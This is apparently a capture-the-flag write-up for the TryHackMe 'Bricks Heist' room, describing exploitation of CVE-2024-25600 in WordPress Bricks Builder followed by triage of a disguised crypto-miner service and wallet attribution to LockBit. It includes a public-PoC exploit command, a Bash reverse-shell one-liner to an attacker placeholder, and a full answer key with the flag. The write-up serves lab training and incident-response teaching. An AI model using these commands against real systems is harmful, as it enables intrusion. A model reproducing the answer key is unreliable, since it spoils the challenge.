# TryHack3M: Bricks Heist

![118 TryHack3M: Bricks Heist](../assets/tryhack3mbricksheist.jpg)

- **Room:** https://tryhackme.com/room/tryhack3mbricksheist
- **Difficulty:** Easy
- **Duration:** 60 min
- **Type:** Challenge — WordPress RCE, then incident-response triage and wallet attribution
- **Creator:** Not stated on the room page
- **Official description:** "Crack the code, command the exploit! Dive into the heart of the system with just an RCE CVE as your key."

## Learning objectives

- Enumerate a Linux/WordPress target with Nmap and identify the real attack surface among decoy services.
- Fingerprint WordPress core and theme versions with WPScan, including `--disable-tls-checks` for a self-signed certificate.
- Research a version-specific CVE and use a public PoC for unauthenticated RCE (CVE-2024-25600, Bricks Builder).
- Stabilise a limited web shell into an interactive reverse shell.
- Perform post-exploitation triage: inspect running systemd services, spot masquerading persistence, and follow `ExecStart` to a miner binary and its log/config.
- Decode layered obfuscation (hex to Base64 to Base64) and validate a Bitcoin address, distinguishing the real address from a near-identical decoy.
- Trace wallet transactions to a sanctioned entity for threat-group attribution.

## Tools used

`nmap`, `/etc/hosts` entry for `bricks.thm`, browser, WPScan, a public CVE-2024-25600 PoC (Python), Netcat, `systemctl`, CyberChef or manual decoding, and a blockchain explorer.

## Diagrams

### From theme version to threat group

```mermaid
flowchart TD
    A[WordPress site bricks.thm] --> B[WPScan: Bricks theme 1.9.5]
    B --> C[CVE-2024-25600 unauthenticated RCE]
    C --> D[Shell as apache]
    D --> E[Hidden .txt flag in web folder]
    D --> F["systemctl: ubuntu.service<br/>TRYHACK3M"]
    F --> G["ExecStart nm-inet-dialog<br/>masquerading miner"]
    G --> H[inet.conf miner log]
    H --> I["Decode ID: hex, Base64, Base64"]
    I --> J[Validate wallet on-chain]
    J --> K[OFAC counterparty: LockBit]
```

*Diagram: one vulnerable theme version leads to a shell, a disguised miner service, and on-chain attribution. Diagram created for this writeup.*

### Attack chain

```mermaid
flowchart LR
    A["nmap: 22, 80 decoy,<br/>443 WordPress, 3306 decoy"] --> B[WPScan theme version]
    B --> C[CVE-2024-25600 PoC]
    C --> D[apache shell]
    D --> E[systemd triage]
    E --> F[Miner log + wallet]
    F --> G[LockBit attribution]
```

*Diagram: fingerprinting beats brute force — the decoy services are not the entry point. Diagram created for this writeup.*

## Methodology

Story: Brick Press Media Co. was building a web theme; Agent Murphy's server is compromised and they have lost access. Hack back the server and identify what happened. First add the host entry the room asks for:

```bash
echo "<MACHINE_IP> bricks.thm" | sudo tee -a /etc/hosts
```

### 1. Recon

```bash
nmap -A <MACHINE_IP>
```

Agreed open ports:

```text
22/tcp   open  ssh    OpenSSH 8.2p1 Ubuntu
80/tcp   open  http   Python http.server / WebSockify (decoy)
443/tcp  open  https  Apache, "Brick by Brick", WordPress 6.5, self-signed cert
3306/tcp open  mysql  (decoy / not the entry point)
```

### 2. WordPress enumeration

```bash
wpscan --url https://bricks.thm --disable-tls-checks
```

Key finding: **Bricks theme (Bricks Builder) version 1.9.5** at `/wp-content/themes/bricks/`, on WordPress 6.5. XML-RPC, user enumeration, phpMyAdmin files and `/cgi-bin/` are dead ends.

### 3. Exploitation — CVE-2024-25600

Bricks Builder up to 1.9.6 is vulnerable to CVE-2024-25600, critical unauthenticated RCE: user-controlled input reaches `eval()` in the Bricks query/render-element handling. Run a public PoC against the site:

```bash
python3 CVE-2024-25600.py -u https://bricks.thm
```

Result: an interactive shell as `uid=1001(apache) gid=1001(apache)`. Stabilise if needed with a Netcat listener and a Bash reverse shell:

```bash
# Attacker:
nc -lnvp 4444
# Target, from the PoC shell:
bash -c 'exec bash -i &>/dev/tcp/<ATTACKER_IP>/4444 <&1'
```

No privilege escalation is required for any question; `wp-config.php` credentials are a decoy.

### 4. Hidden .txt in the web folder

```bash
ls
cat 650c844110baced87e1606453b93f22a.txt
```

```text
THM{fl46_650c844110baced87e1606453b93f22a}
```

### 5. Suspicious process and service

`ps aux` does not make the miner obvious. Audit systemd instead:

```bash
systemctl list-units --type=service --state=running
```

One unit stands out by its description:

```text
ubuntu.service    loaded active running TRYHACK3M
```

```bash
systemctl -l status ubuntu.service
systemctl cat ubuntu.service
```

```text
● ubuntu.service - TRYHACK3M
   Loaded: loaded (/etc/systemd/system/ubuntu.service; enabled; vendor preset: enabled)
   Main PID: 2715 (nm-inet-dialog)
   CGroup: /system.slice/ubuntu.service
           ├─2715 /lib/NetworkManager/nm-inet-dialog
           └─2716 /lib/NetworkManager/nm-inet-dialog
```

```ini
[Unit]
Description=TRYHACK3M
[Service]
Type=simple
ExecStart=/lib/NetworkManager/nm-inet-dialog
Restart=on-failure
[Install]
WantedBy=multi-user.target
```

Suspicious process: **`nm-inet-dialog`**, masquerading as a NetworkManager component. Affiliated service: **`ubuntu.service`**.

### 6. Miner log file

Follow `ExecStart` to `/lib/NetworkManager/` and read everything there:

```bash
cd /lib/NetworkManager
ls
cat inet.conf
```

`inet.conf` is the miner log/config despite the `.conf` extension, containing an `ID:` hex string and mining log lines. Checking `/var/log/` first finds nothing.

### 7. Wallet address

Decode the `ID:` value: **hex, then Base64, then Base64** (or CyberChef Magic). The output contains two near-identical Bech32 addresses:

```text
bc1qyk79fcp9hd5kreprce89tkh4wrtl8avt4l67qa      <- valid / answer
bc1qyk79fcp9had5kreprce89tkh4wrtl8avt4l67qa     <- decoy (extra 'a')
```

Validate both in a blockchain explorer: only the first is recognised.

### 8. Threat-group attribution

Examine the valid wallet's transaction history, identify a counterparty wallet linked to a US-sanctioned entity, and check it against OFAC sanctions data. The counterparty belongs to **LockBit**, the ransomware group.

## All Questions & Answers

| Task | Question | Answer |
|------|----------|--------|
| 1 TryHack3M: Bricks Heist | What is the content of the hidden .txt file in the web folder? | `THM{fl46_650c844110baced87e1606453b93f22a}` — Verify in lab |
| 1 TryHack3M: Bricks Heist | What is the name of the suspicious process? | `nm-inet-dialog` |
| 1 TryHack3M: Bricks Heist | What is the service name affiliated with the suspicious process? | `ubuntu.service` |
| 1 TryHack3M: Bricks Heist | What is the log file name of the miner instance? | `inet.conf` |
| 1 TryHack3M: Bricks Heist | What is the wallet address of the miner instance? | `bc1qyk79fcp9hd5kreprce89tkh4wrtl8avt4l67qa` |
| 1 TryHack3M: Bricks Heist | The wallet address used has been involved in transactions between wallets belonging to which threat group? | `LockBit` |

Note: Verification — slug `tryhack3mbricksheist`, Easy difficulty and 60 min duration verified against the completed-room card; description, story and the six questions verified against the official room page. Process, service, log file, wallet and LockBit answers agree across multiple walkthroughs. The hidden-.txt flag is printed in full by one walkthrough and screenshot-only/redacted in others, with no conflicting value — hence Verify in lab. Two public PoC variants for the same CVE are in circulation; either works. The decoy wallet with the extra `a` (`...9had5...`) is invalid and must not be submitted.

## Key takeaways

- **Version fingerprinting beats brute force:** SSH, MySQL, WebSockify, phpMyAdmin and user enumeration were decoys; the Bricks theme version was the whole entry point.
- **A page-builder theme can be a critical RCE surface** — patch themes/plugins and do not expose builders unnecessarily.
- **Persistence hides in plain sight:** `ubuntu.service` running `/lib/NetworkManager/nm-inet-dialog` looks legitimate. Audit running services and `ExecStart`, not just `ps`.
- **Misleading extensions mislead:** the miner "log file" is `inet.conf`; follow the service definition and read the whole directory.
- **Validate decoded values:** layered encoding plus a one-character decoy wallet tests whether you check on-chain before answering.
- **IR does not stop at the host:** wallet tracing to OFAC-sanctioned LockBit infrastructure turns a compromised WordPress box into a threat-intel finding.

## Sources

- Official room: https://tryhackme.com/room/tryhack3mbricksheist
